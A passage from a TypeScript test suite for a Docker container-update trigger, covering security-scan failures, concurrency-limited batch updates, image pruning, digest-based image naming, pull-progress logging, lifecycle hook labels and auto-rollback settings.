  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Image signature verification failed: cosign crashed',
  );

  expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'security-signature-failed' });
});

test('trigger should use fallback message when sbom generation fails without error', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      sbom: { enabled: true, formats: ['spdx-json'] },
    }),
  );
  mockScanImageForVulnerabilities.mockResolvedValue(createSecurityScanResult());
  mockGenerateImageSbom.mockResolvedValue(
    createSbomResult({ status: 'error', documents: {}, error: '' }),
  );
  stubTriggerFlow({ running: true });

  await expect(docker.trigger(createTriggerContainer())).resolves.toBeUndefined();

  expect(mockAuditCounterInc).toHaveBeenCalledWith(
    expect.objectContaining({ action: 'security-sbom-failed' }),
  );
});

test('trigger should use fallback message when security scan errors without error', async () => {
  mockGetSecurityConfiguration.mockReturnValue(createSecurityConfiguration());
  mockScanImageForVulnerabilities.mockResolvedValue(
    createSecurityScanResult({ status: 'error', error: '' }),
  );
  stubTriggerFlow({ running: true });

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Security scan failed: unknown scanner error',
  );
});

test('persistSecurityState should warn when container store update fails', async () => {
  const storeContainer = await import('../../../store/container.js');
  storeContainer.updateContainer.mockImplementationOnce(() => {
    throw new Error('store unavailable');
  });
  const logContainer = createMockLog('warn');

  await docker.persistSecurityState(
    createTriggerContainer(),
    { slot: 'current', scan: createSecurityScanResult() },
    logContainer,
  );

  expect(logContainer.warn).toHaveBeenCalledWith(
    expect.stringContaining('Unable to persist security state (store unavailable)'),
  );
});

test('persistSecurityState should merge with existing security state from store', async () => {
  const storeContainer = await import('../../../store/container.js');
  storeContainer.getContainer.mockReturnValue({
    id: '123456789',
    security: {
      scan: createSecurityScanResult(),
    },
  });
  const logContainer = createMockLog('warn');

  await docker.persistSecurityState(
    createTriggerContainer(),
    { slot: 'current', signature: createSignatureVerificationResult() },
    logContainer,
  );

  expect(storeContainer.updateContainer).toHaveBeenCalledWith(
    expect.objectContaining({
      security: expect.objectContaining({
        scan: expect.any(Object),
        signature: expect.any(Object),
      }),
    }),
  );
});

// --- triggerBatch ---

test('triggerBatch should call trigger for each container', async () => {
  const triggerSpy = vi.spyOn(docker, 'trigger').mockResolvedValue();
  const containers = [{ name: 'c1' }, { name: 'c2' }];
  await docker.triggerBatch(containers);
  expect(triggerSpy).toHaveBeenCalledTimes(2);
  expect(triggerSpy).toHaveBeenCalledWith({ name: 'c1' });
  expect(triggerSpy).toHaveBeenCalledWith({ name: 'c2' });
});

test('trigger refuses a locally built image instead of replacing it with the upstream base', async () => {
  const createTriggerContext = vi.spyOn(docker, 'createTriggerContext');

  await expect(
    docker.trigger({ name: 'myapp', image: { isLocalImage: true }, updateAvailable: true }),
  ).rejects.toThrow('locally built image');
  expect(createTriggerContext).not.toHaveBeenCalled();
});

test('triggerBatch defaults to concurrency 1 (serialises) when nothing is configured', async () => {
  const prevConcurrency = ddEnvVars.DD_UPDATE_CONCURRENCY;
  delete ddEnvVars.DD_UPDATE_CONCURRENCY;
  try {
    const containers = Array.from({ length: 4 }, (_, index) => ({ name: `c${index}` }));
    let inFlight = 0;
    let maxInFlight = 0;
    // The concurrency gate lives inside trigger(), around the call to
    // runContainerUpdateLifecycle() — spy there so the semaphore acquire/
    // release actually runs, unlike spying on trigger() itself.
    const lifecycleSpy = vi
      .spyOn(docker, 'runContainerUpdateLifecycle')
      .mockImplementation(async () => {
        inFlight += 1;
        maxInFlight = Math.max(maxInFlight, inFlight);
        await new Promise((resolve) => setTimeout(resolve, 5));
        inFlight -= 1;
      });

    await docker.triggerBatch(containers);

    expect(lifecycleSpy).toHaveBeenCalledTimes(containers.length);
    expect(maxInFlight).toBe(1);
  } finally {
    if (prevConcurrency === undefined) {
      delete ddEnvVars.DD_UPDATE_CONCURRENCY;
    } else {
      ddEnvVars.DD_UPDATE_CONCURRENCY = prevConcurrency;
    }
  }
});

test('triggerBatch runs up to the configured concurrency at once and never above it', async () => {
  docker.configuration = { ...configurationValid, concurrency: 3 };
  const containers = Array.from({ length: 8 }, (_, index) => ({ name: `c${index}` }));
  let inFlight = 0;
  let maxInFlight = 0;
  const lifecycleSpy = vi
    .spyOn(docker, 'runContainerUpdateLifecycle')
    .mockImplementation(async () => {
      inFlight += 1;
      maxInFlight = Math.max(maxInFlight, inFlight);
      await new Promise((resolve) => setTimeout(resolve, 10));
      inFlight -= 1;
    });

  await docker.triggerBatch(containers);

  expect(lifecycleSpy).toHaveBeenCalledTimes(containers.length);
  expect(maxInFlight).toBe(3);
  expect(maxInFlight).toBeLessThanOrEqual(3);
});

test('trigger skips an update cancelled while queued and releases the semaphore', async () => {
  docker.configuration = { ...configurationValid, concurrency: 1 };
  let releaseFirst: () => void = () => {};
  const firstGate = new Promise<void>((resolve) => {
    releaseFirst = resolve;
  });
  const lifecycleSpy = vi
    .spyOn(docker, 'runContainerUpdateLifecycle')
    .mockImplementationOnce(async () => {
      await firstGate;
    })
    .mockImplementation(async () => undefined);

  const first = docker.trigger({ name: 'first' }, { operationId: 'op-first' });
  const queued = docker.trigger({ name: 'queued' }, { operationId: 'op-queued' });
  const third = docker.trigger({ name: 'third' }, { operationId: 'op-third' });
  // Operator cancels the queued operation while it waits for a permit.
  mockIsOperationCancelRequested.mockImplementation(
    (operationId: string) => operationId === 'op-queued',
  );
  releaseFirst();
  await Promise.all([first, queued, third]);

  const names = lifecycleSpy.mock.calls.map(([container]) => (container as any).name);
  expect(names).toEqual(['first', 'third']);
});

test('trigger runs the lifecycle when no operation id is supplied', async () => {
  const lifecycleSpy = vi.spyOn(docker, 'runContainerUpdateLifecycle').mockResolvedValue(undefined);

  await docker.trigger({ name: 'no-op-id' });

  expect(mockIsOperationCancelRequested).not.toHaveBeenCalled();
  expect(lifecycleSpy).toHaveBeenCalledTimes(1);
});

test('triggerBatch: a per-action concurrency override wins over the global default', async () => {
  const prevConcurrency = ddEnvVars.DD_UPDATE_CONCURRENCY;
  ddEnvVars.DD_UPDATE_CONCURRENCY = '1';
  try {
    docker.configuration = { ...configurationValid, concurrency: 3 };

    const containers = Array.from({ length: 6 }, (_, index) => ({ name: `c${index}` }));
    let inFlight = 0;
    let maxInFlight = 0;
    vi.spyOn(docker, 'runContainerUpdateLifecycle').mockImplementation(async () => {
      inFlight += 1;
      maxInFlight = Math.max(maxInFlight, inFlight);
      await new Promise((resolve) => setTimeout(resolve, 10));
      inFlight -= 1;
    });

    await docker.triggerBatch(containers);

    expect(maxInFlight).toBe(3);
  } finally {
    if (prevConcurrency === undefined) {
      delete ddEnvVars.DD_UPDATE_CONCURRENCY;
    } else {
      ddEnvVars.DD_UPDATE_CONCURRENCY = prevConcurrency;
    }
  }
});

test('triggerBatch releases a failing container update slot so the remaining queue still runs', async () => {
  docker.configuration = { ...configurationValid, concurrency: 1 };
  const containers = [{ name: 'fails' }, { name: 'c1' }, { name: 'c2' }];
  const lifecycleSpy = vi
    .spyOn(docker, 'runContainerUpdateLifecycle')
    .mockImplementation(async (container: { name: string }) => {
      if (container.name === 'fails') {
        throw new Error('update failed');
      }
    });

  await expect(docker.triggerBatch(containers)).rejects.toThrow('update failed');
  // Give the still-in-flight limiter callbacks (queued behind the rejected
  // one) a turn to run and release their slot.
  await new Promise((resolve) => setTimeout(resolve, 20));

  expect(lifecycleSpy).toHaveBeenCalledTimes(containers.length);
});

test('triggerBatch should forward runtimeContext when provided', async () => {
  const triggerSpy = vi.spyOn(docker, 'trigger').mockResolvedValue();
  const runtimeContext = { operationId: 'batch-op-1' };
  const containers = [{ name: 'c1' }, { name: 'c2' }];

  await docker.triggerBatch(containers, runtimeContext);

  expect(triggerSpy).toHaveBeenCalledTimes(2);
  expect(triggerSpy).toHaveBeenCalledWith({ name: 'c1' }, runtimeContext);
  expect(triggerSpy).toHaveBeenCalledWith({ name: 'c2' }, runtimeContext);
});

test('triggerBatch can wait for siblings before reporting an update failure', async () => {
  const sibling = Promise.withResolvers<void>();
  vi.spyOn(docker, 'trigger')
    .mockRejectedValueOnce(new Error('update failed'))
    .mockReturnValueOnce(sibling.promise);
  const batch = docker.triggerBatch([{ name: 'fails' }, { name: 'sibling' }], undefined, true);
  const rejected = vi.fn();
  const result = batch.catch(rejected);

  try {
    await new Promise<void>((resolve) => setImmediate(resolve));
    expect(rejected).not.toHaveBeenCalled();
  } finally {
    sibling.resolve();
    await result;
  }
  expect(rejected).toHaveBeenCalledWith(new Error('update failed'));
});

test('trigger() bounds concurrency across independent calls, not just within one triggerBatch() call', async () => {
  // runAcceptedContainerUpdates() (manual bulk "Update All", dependency
  // chains, startup recovery) dispatches one docker.trigger() call per
  // container from its own wave-worker pool — there is no shared
  // triggerBatch() call for it to fan out inside of. Simulate that by
  // calling trigger() directly, several times concurrently, and confirm
  // the configured concurrency still bounds how many run at once.
  docker.configuration = { ...configurationValid, concurrency: 2 };
  let inFlight = 0;
  let maxInFlight = 0;
  vi.spyOn(docker, 'runContainerUpdateLifecycle').mockImplementation(async () => {
    inFlight += 1;
    maxInFlight = Math.max(maxInFlight, inFlight);
    await new Promise((resolve) => setTimeout(resolve, 10));
    inFlight -= 1;
  });

  const containers = Array.from({ length: 5 }, (_, index) => ({ name: `c${index}` }));
  await Promise.all(containers.map((container) => docker.trigger(container)));

  expect(maxInFlight).toBeLessThanOrEqual(2);
  expect(maxInFlight).toBeGreaterThan(0);
});

// --- pruneImages (parametric: exclusion filters) ---

describe('pruneImages exclusion filters', () => {
  test.each([
    {
      scenario: 'should exclude the current tag when updateKind is digest',
      images: [
        { Id: 'image-current', RepoTags: ['ecr.example.com/repo:nginx-prod'] },
        { Id: 'image-other', RepoTags: ['ecr.example.com/repo:other-tag'] },
      ],
      container: createPruneContainer({
        image: {
          registry: { name: 'custom.ecr', url: 'ecr.example.com' },
          name: 'repo',
          tag: { value: 'nginx-prod' },
        },
        updateKind: {
          kind: 'digest',
          localValue: 'sha256:olddigest',
          remoteValue: 'sha256:newdigest',
        },
      }),
      expectedGetImageCalls: 1,
      expectedGetImageArgs: ['ecr.example.com/repo:other-tag'],
    },
    {
      scenario: 'should exclude the current tag when updateKind is tag',
      images: [
        { Id: 'image-current', RepoTags: ['ecr.example.com/repo:1.0.0'] },
        { Id: 'image-other', RepoTags: ['ecr.example.com/repo:0.9.0'] },
      ],
      container: createPruneContainer(),
      expectedGetImageCalls: 1,
      expectedGetImageArgs: ['ecr.example.com/repo:0.9.0'],
    },
  ])('$scenario', async ({ images, container, expectedGetImageCalls, expectedGetImageArgs }) => {
    const mockDockerApi = createPruneDockerApi(images);

    await docker.pruneImages(mockDockerApi, createPruneRegistry(), container, log);

    expect(mockDockerApi.getImage).toHaveBeenCalledTimes(expectedGetImageCalls);
    for (const arg of expectedGetImageArgs) {
      expect(mockDockerApi.getImage).toHaveBeenCalledWith(arg);
    }
  });
});

describe('pruneImages should not prune excluded images', () => {
  test.each([
    {
      scenario: 'images from different registries',
      images: [{ Id: 'image-diff-registry', RepoTags: ['other-registry.com/repo:0.9.0'] }],
    },
    {
      scenario: 'images with different names',
      images: [{ Id: 'image-diff-name', RepoTags: ['ecr.example.com/other-repo:0.9.0'] }],
    },
    {
      scenario: 'images matching remoteValue',
      images: [{ Id: 'image-remote', RepoTags: ['ecr.example.com/repo:2.0.0'] }],
    },
  ])('$scenario', async ({ images }) => {
    const mockDockerApi = createPruneDockerApi(images);

    await docker.pruneImages(mockDockerApi, createPruneRegistry(), createPruneContainer(), log);

    expect(mockDockerApi.getImage).not.toHaveBeenCalled();
  });
});

describe('pruneImages edge cases', () => {
  test.each([
    {
      scenario: 'should exclude images without RepoTags (null)',
      images: [{ Id: 'image-no-tags', RepoTags: null }],
    },
    {
      scenario: 'should exclude images without RepoTags (empty)',
      images: [{ Id: 'image-empty-tags', RepoTags: [] }],
    },
    {
      scenario: 'should exclude images without RepoTags (null and empty)',
      images: [
        { Id: 'image-no-tags', RepoTags: null },
        { Id: 'image-empty-tags', RepoTags: [] },
      ],
    },
  ])('$scenario', async ({ images }) => {
    const mockDockerApi = createPruneDockerApi(images);

    await docker.pruneImages(mockDockerApi, createPruneRegistry(), createPruneContainer(), log);

    expect(mockDockerApi.getImage).not.toHaveBeenCalled();
  });

  test('should warn when error occurs during pruning', async () => {
    const mockDockerApi = {
      listImages: vi.fn().mockRejectedValue(new Error('list failed')),
    };
    const logContainer = createMockLog('info', 'warn');

    await docker.pruneImages(mockDockerApi, {}, createPruneContainer(), logContainer);

    expect(logContainer.warn).toHaveBeenCalledWith(expect.stringContaining('list failed'));
  });

  test('prunes a short Hub tag when the deployment image has a domain', async () => {
    const mockDockerApi = createPruneDockerApi([
      { Id: 'image-no-domain', RepoTags: ['repo:0.9.0'] },
    ]);
    const container = createPruneContainer({
      image: {
        registry: { name: 'hub.public', url: 'docker.io' },
        name: 'library/repo',
        tag: { value: '1.0.0' },
      },
    });

    await docker.pruneImages(mockDockerApi, new Hub(), container, log);

    expect(mockDockerApi.getImage).toHaveBeenCalledExactlyOnceWith('repo:0.9.0');
  });
});

// --- Duplicate pruneImages tests (longer-form, kept for backward compatibility) ---

test('pruneImages should exclude images with different names', async () => {
  const mockDockerApi = createPruneDockerApi([
    { Id: 'image-different-name', RepoTags: ['ecr.example.com/different-repo:1.0.0'] },
  ]);
  const containerTagUpdate = createPruneContainer();

  await docker.pruneImages(mockDockerApi, createPruneRegistry(), containerTagUpdate, log);

  expect(mockDockerApi.getImage).not.toHaveBeenCalled();
});

test('pruneImages should exclude candidate image (remoteValue)', async () => {
  const mockDockerApi = createPruneDockerApi([
    { Id: 'image-candidate', RepoTags: ['ecr.example.com/repo:2.0.0'] },
  ]);
  const containerTagUpdate = createPruneContainer();

  await docker.pruneImages(mockDockerApi, createPruneRegistry(), containerTagUpdate, log);

  expect(mockDockerApi.getImage).not.toHaveBeenCalled();
});

test('pruneImages should exclude images without RepoTags', async () => {
  const mockDockerApi = createPruneDockerApi([
    { Id: 'image-no-tags', RepoTags: [] },
    { Id: 'image-null-tags' },
  ]);

  await docker.pruneImages(mockDockerApi, createPruneRegistry(), createPruneContainer(), log);

  expect(mockDockerApi.getImage).not.toHaveBeenCalled();
});

test('pruneImages should exclude images with different registry', async () => {
  const mockDockerApi = createPruneDockerApi([
    { Id: 'image-diff-registry', RepoTags: ['other-registry.io/repo:0.8.0'] },
  ]);

  await docker.pruneImages(mockDockerApi, createPruneRegistry(), createPruneContainer(), log);

  expect(mockDockerApi.getImage).not.toHaveBeenCalled();
});

test('pruneImages should warn when error occurs during pruning', async () => {
  const mockDockerApi = {
    listImages: vi.fn().mockRejectedValue(new Error('list failed')),
  };
  const logContainer = createMockLog('info', 'warn');

  await docker.pruneImages(mockDockerApi, {}, createPruneContainer(), logContainer);

  expect(logContainer.warn).toHaveBeenCalledWith(expect.stringContaining('list failed'));
});

// --- getNewImageFullName ---

test('getNewImageFullName should use tag value for digest updates', () => {
  const mockRegistry = {
    getImageFullName: (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
  };
  const containerDigest = {
    image: {
      name: 'test/test',
      tag: { value: 'nginx-prod' },
      registry: { url: 'my-registry' },
    },
    updateKind: { kind: 'digest', remoteValue: 'sha256:newdigest' },
  };
  const result = docker.getNewImageFullName(mockRegistry, containerDigest);
  expect(result).toBe('my-registry/test/test:nginx-prod');
});

test('getNewImageFullName pulls the lag target by digest instead of the moving tag', () => {
  const mockRegistry = {
    getImageFullName: vi.fn(
      (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
    ),
  };
  const lagContainer = {
    image: {
      name: 'test/test',
      tag: { value: 'beta' },
      registry: { url: 'my-registry' },
    },
    result: { digest: 'sha256:target', channelMaturity: { lag: true } },
    updateKind: { kind: 'digest', remoteValue: 'sha256:target' },
  };

  expect(docker.getNewImageFullName(mockRegistry, lagContainer)).toBe(
    'my-registry/test/test:beta@sha256:target',
  );
  expect(mockRegistry.getImageFullName).toHaveBeenCalledWith(lagContainer.image, 'beta');
});

test('getNewImageFullName falls back to the bare digest when a lag container has no tag to keep', () => {
  const mockRegistry = {
    getImageFullName: vi.fn(
      (image, tagOrDigest) => `${image.registry.url}/${image.name}@${tagOrDigest}`,
    ),
  };
  const lagContainer = {
    image: { name: 'test/test', tag: { value: 'sha256:pinned' }, registry: { url: 'my-registry' } },
    result: { digest: 'sha256:target', channelMaturity: { lag: true } },
    updateKind: { kind: 'digest', remoteValue: 'sha256:target' },
  };

  expect(docker.getNewImageFullName(mockRegistry, lagContainer)).toBe(
    'my-registry/test/test@sha256:target',
  );
});

test('getNewImageFullName keeps pulling the tag for a channel container without lag', () => {
  const mockRegistry = {
    getImageFullName: vi.fn(
      (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
    ),
  };
  const holdContainer = {
    image: { name: 'test/test', tag: { value: 'beta' }, registry: { url: 'my-registry' } },
    result: { digest: 'sha256:head', channelMaturity: { lag: false } },
    updateKind: { kind: 'digest', remoteValue: 'sha256:head' },
  };

  expect(docker.getNewImageFullName(mockRegistry, holdContainer)).toBe(
    'my-registry/test/test:beta',
  );
});

test('getNewImageFullName should use remote digest for digest-pinned updates', () => {
  const mockRegistry = {
    getImageFullName: vi.fn(
      (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
    ),
  };
  const containerDigestPinned = {
    image: {
      name: 'test/test',
      tag: { value: 'sha256:olddigest' },
      registry: { url: 'my-registry' },
    },
    updateKind: { kind: 'digest', remoteValue: 'sha256:newdigest' },
  };

  docker.getNewImageFullName(mockRegistry, containerDigestPinned);

  expect(mockRegistry.getImageFullName).toHaveBeenCalledWith(
    containerDigestPinned.image,
    'sha256:newdigest',
  );
});

test('getNewImageFullName should fall back to the current digest when a digest-pinned update omits remoteValue', () => {
  const mockRegistry = {
    getImageFullName: vi.fn(
      (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
    ),
  };
  const containerDigestPinned = {
    image: {
      name: 'test/test',
      tag: { value: 'sha256:currentdigest' },
      registry: { url: 'my-registry' },
    },
    updateKind: { kind: 'digest', remoteValue: undefined },
  };

  docker.getNewImageFullName(mockRegistry, containerDigestPinned);

  expect(mockRegistry.getImageFullName).toHaveBeenCalledWith(
    containerDigestPinned.image,
    'sha256:currentdigest',
  );
});

test('getNewImageFullName should fall back to tag value when remoteValue is undefined', () => {
  const mockRegistry = {
    getImageFullName: (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
  };
  const containerUnknown = {
    image: {
      name: 'test/test',
      tag: { value: 'latest' },
      registry: { url: 'my-registry' },
    },
    updateKind: { kind: 'unknown', remoteValue: undefined },
  };
  const result = docker.getNewImageFullName(mockRegistry, containerUnknown);
  expect(result).toBe('my-registry/test/test:latest');
});

// --- createPullProgressLogger ---

test('createPullProgressLogger should throttle duplicate snapshots within interval', () => {
  const logContainer = createMockLog('debug');
  const logger = docker.createPullProgressLogger(logContainer, 'test:1.0');

  logger.onProgress({
    status: 'Downloading',
    id: 'layer-1',
    progressDetail: { current: 50, total: 100 },
  });
  expect(logContainer.debug).toHaveBeenCalledTimes(1);

  // Immediate repeat with same data should be throttled
  logger.onProgress({
    status: 'Downloading',
    id: 'layer-1',
    progressDetail: { current: 50, total: 100 },
  });
  expect(logContainer.debug).toHaveBeenCalledTimes(1);

  // Different data but within interval should still be throttled
  logger.onProgress({
    status: 'Downloading',
    id: 'layer-1',
    progressDetail: { current: 75, total: 100 },
  });
  expect(logContainer.debug).toHaveBeenCalledTimes(1);
});

test('createPullProgressLogger should handle null/undefined progressEvent', () => {
  const logContainer = createMockLog('debug');
  const logger = docker.createPullProgressLogger(logContainer, 'test:1.0');
  logger.onProgress(null);
  logger.onProgress(undefined);
  expect(logContainer.debug).not.toHaveBeenCalled();
});

test('createPullProgressLogger onDone should force log regardless of interval', () => {
  const logContainer = createMockLog('debug');
  const logger = docker.createPullProgressLogger(logContainer, 'test:1.0');
  logger.onProgress({
    status: 'Downloading',
    id: 'l1',
    progressDetail: { current: 50, total: 100 },
  });
  logger.onDone({ status: 'Download complete', id: 'l1' });
  expect(logContainer.debug).toHaveBeenCalledTimes(2);
});

test('createPullProgressLogger should use default status when progress event has no status', () => {
  const logContainer = createMockLog('debug');
  const logger = docker.createPullProgressLogger(logContainer, 'test:1.0');

  logger.onProgress({});

  expect(logContainer.debug).toHaveBeenCalledWith('Pull progress for test:1.0: progress');
});

// --- formatPullProgress ---

test('formatPullProgress should return string progress when progressDetail is missing', () => {
  expect(docker.formatPullProgress({ progress: '[==> ] 50%' })).toBe('[==> ] 50%');
});

test('formatPullProgress should return undefined when no progress data', () => {
  expect(docker.formatPullProgress({ status: 'Waiting' })).toBeUndefined();
  expect(docker.formatPullProgress({})).toBeUndefined();
});

test('formatPullProgress should return formatted percentage', () => {
  expect(docker.formatPullProgress({ progressDetail: { current: 50, total: 200 } })).toBe(
    '50/200 (25%)',
  );
});

// --- Lifecycle hooks ---

describe('lifecycle hooks', () => {
  beforeEach(() => {
    docker.configuration = { ...configurationValid, dryrun: false, prune: false };
    docker.log = log;
    stubTriggerFlow({ running: true });
    mockRunHook.mockReset();
    mockAuditCounterInc.mockReset();
  });

  test('trigger should run pre-hook before pull and post-hook after recreate', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: 'ok', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.hook.pre': 'echo before', 'dd.hook.post': 'echo after' },
      }),
    );

    expect(mockRunHook).toHaveBeenCalledTimes(2);
    expect(mockRunHook).toHaveBeenCalledWith(
      'echo before',
      expect.objectContaining({ label: 'pre-update' }),
    );
    expect(mockRunHook).toHaveBeenCalledWith(
      'echo after',
      expect.objectContaining({ label: 'post-update' }),
    );
  });

  test('trigger should emit hook-configured audit when hook labels are present', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: 'ok', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.hook.pre': 'echo before' },
      }),
    );

    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-configured' });
    expect(mockInsertAudit).toHaveBeenCalledWith(
      expect.objectContaining({
        action: 'hook-configured',
        status: 'info',
        details: expect.stringContaining('pre=true'),
      }),
    );
  });

  test('trigger should not call hooks when no hook labels are set', async () => {
    await docker.trigger(createTriggerContainer());

    expect(mockRunHook).not.toHaveBeenCalled();
  });

  test('trigger should abort when pre-hook fails and hookPreAbort is true (default)', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 1, stdout: '', stderr: 'err', timedOut: false });

    await expect(
      docker.trigger(
        createTriggerContainer({
          labels: { 'dd.hook.pre': 'exit 1' },
        }),
      ),
    ).rejects.toThrowError('Pre-update hook exited with code 1');

    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-pre-failed' });
  });

  test('trigger should continue when pre-hook fails and hookPreAbort is false', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 1, stdout: '', stderr: 'err', timedOut: false });

    await expect(
      docker.trigger(
        createTriggerContainer({
          labels: { 'dd.hook.pre': 'exit 1', 'dd.hook.pre.abort': 'false' },
        }),
      ),
    ).resolves.toBeUndefined();

    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-pre-failed' });
  });

  test('trigger should abort when pre-hook times out and hookPreAbort is true', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 1, stdout: '', stderr: '', timedOut: true });

    await expect(
      docker.trigger(
        createTriggerContainer({
          labels: { 'dd.hook.pre': 'sleep 100', 'dd.hook.timeout': '500' },
        }),
      ),
    ).rejects.toThrowError('Pre-update hook timed out after 500ms');
  });

  test('trigger should ignore removed wud.* hook labels', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: 'ok', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'wud.hook.pre': 'echo legacy-pre', 'wud.hook.post': 'echo legacy-post' },
      }),
    );

    expect(mockRunHook).not.toHaveBeenCalled();
  });

  test('trigger should not abort on post-hook failure', async () => {
    mockRunHook
      .mockResolvedValueOnce({ exitCode: 0, stdout: 'ok', stderr: '', timedOut: false })
      .mockResolvedValueOnce({ exitCode: 1, stdout: '', stderr: 'post-err', timedOut: false });

    await expect(
      docker.trigger(
        createTriggerContainer({
          labels: { 'dd.hook.pre': 'echo before', 'dd.hook.post': 'exit 1' },
        }),
      ),
    ).resolves.toBeUndefined();

    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-pre-success' });
    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-post-failed' });
  });

  test('trigger should emit hook-post-success audit on successful post-hook', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: 'done', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.hook.post': 'echo done' },
      }),
    );

    expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-post-success' });
  });

  test('trigger should pass hook environment variables', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.hook.pre': 'echo $DD_CONTAINER_NAME' },
      }),
    );

    expect(mockRunHook).toHaveBeenCalledWith(
      'echo $DD_CONTAINER_NAME',
      expect.objectContaining({
        env: expect.objectContaining({
          DD_CONTAINER_NAME: 'container-name',
          DD_IMAGE_NAME: 'test/test',
        }),
      }),
    );
  });

  test('trigger should use custom timeout from label', async () => {
    mockRunHook.mockResolvedValue({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.hook.pre': 'echo hi', 'dd.hook.timeout': '30000' },
      }),
    );

    expect(mockRunHook).toHaveBeenCalledWith(
      'echo hi',
      expect.objectContaining({ timeout: 30000 }),
    );
  });
});

// --- Auto-rollback / health monitor integration ---

describe('auto-rollback health monitor integration', () => {
  beforeEach(() => {
    docker.configuration = { ...configurationValid, dryrun: false, prune: false };
    docker.log = log;
    mockRunHook.mockReset();
    mockStartHealthMonitor.mockReset();
    mockStartHealthMonitor.mockReturnValue({ abort: vi.fn() });
  });

  test('trigger should start health monitor when dd.rollback.auto=true and HEALTHCHECK exists', async () => {
    stubTriggerFlow({
      running: true,
      inspectOverrides: { State: { Running: true, Health: { Status: 'healthy' } } },
    });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.rollback.auto': 'true' },
      }),
    );

    expect(mockStartHealthMonitor).toHaveBeenCalledWith(
      expect.objectContaining({
        containerId: '123',
        containerName: 'container-name',
        backupImageTag: '4.5.6',
        window: 300000,
        interval: 10000,
      }),
    );
  });

  test('trigger should NOT start health monitor when dd.rollback.auto is not set', async () => {
    stubTriggerFlow({ running: true });

    await docker.trigger(createTriggerContainer());

    expect(mockStartHealthMonitor).not.toHaveBeenCalled();
  });

  test('trigger should NOT start health monitor when dd.rollback.auto=false', async () => {
    stubTriggerFlow({ running: true });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.rollback.auto': 'false' },
      }),
    );

    expect(mockStartHealthMonitor).not.toHaveBeenCalled();
  });

  test('trigger should warn when auto-rollback enabled but no HEALTHCHECK', async () => {
    const warnSpy = vi.fn();
    const infoSpy = vi.fn();
    const debugSpy = vi.fn();
    docker.log = { child: () => ({ warn: warnSpy, info: infoSpy, debug: debugSpy }) };

    stubTriggerFlow({ running: true, inspectOverrides: { State: { Running: true } } });

    await docker.trigger(
      createTriggerContainer({
        labels: { 'dd.rollback.auto': 'true' },
      }),
    );

    expect(warnSpy).toHaveBeenCalledWith(
      expect.stringContaining('Auto-rollback enabled but container has no HEALTHCHECK defined'),
    );
    expect(mockStartHealthMonitor).not.toHaveBeenCalled();
  });

  test('trigger should use custom window and interval from labels', async () => {
    stubTriggerFlow({
      running: true,
      inspectOverrides: { State: { Running: true, Health: { Status: 'healthy' } } },
    });

    await docker.trigger(
      createTriggerContainer({
        labels: {
          'dd.rollback.auto': 'true',
          'dd.rollback.window': '60000',
          'dd.rollback.interval': '5000',
        },
      }),
    );

    expect(mockStartHealthMonitor).toHaveBeenCalledWith(
      expect.objectContaining({
        window: 60000,
        interval: 5000,
      }),
    );
  });

  test('trigger should ignore removed wud.* auto-rollback labels', async () => {
    stubTriggerFlow({
      running: true,
      inspectOverrides: { State: { Running: true, Health: { Status: 'healthy' } } },
    });

    await docker.trigger(
      createTriggerContainer({
        labels: {
          'wud.rollback.auto': 'true',
          'wud.rollback.window': '120000',
          'wud.rollback.interval': '3000',
        },
      }),
    );

    expect(mockStartHealthMonitor).not.toHaveBeenCalled();
  });
});

describe('getRollbackConfig timer validation', () => {
  beforeEach(() => {
    docker.log = {
      child: vi.fn().mockReturnValue({ warn: vi.fn(), info: vi.fn(), debug: vi.fn() }),
    };
  });

  test('should return defaults when labels produce NaN', () => {
    const result = docker.getRollbackConfig({
      labels: {
        'dd.rollback.auto': 'true',
        'dd.rollback.window': 'abc',
        'dd.rollback.interval': 'xyz',
      },
    });
    expect(result.rollbackWindow).toBe(300000);
    expect(result.rollbackInterval).toBe(10000);
  });

  test('should return defaults when labels are negative', () => {
    const result = docker.getRollbackConfig({
      labels: {
        'dd.rollback.auto': 'true',
        'dd.rollback.window': '-5000',
        'dd.rollback.interval': '-1000',
      },
    });
    expect(result.rollbackWindow).toBe(300000);
    expect(result.rollbackInterval).toBe(10000);
  });

  test('should return defaults when labels are zero', () => {
    const result = docker.getRollbackConfig({
      labels: {
        'dd.rollback.auto': 'true',
        'dd.rollback.window': '0',
        'dd.rollback.interval': '0',
      },
    });
    expect(result.rollbackWindow).toBe(300000);
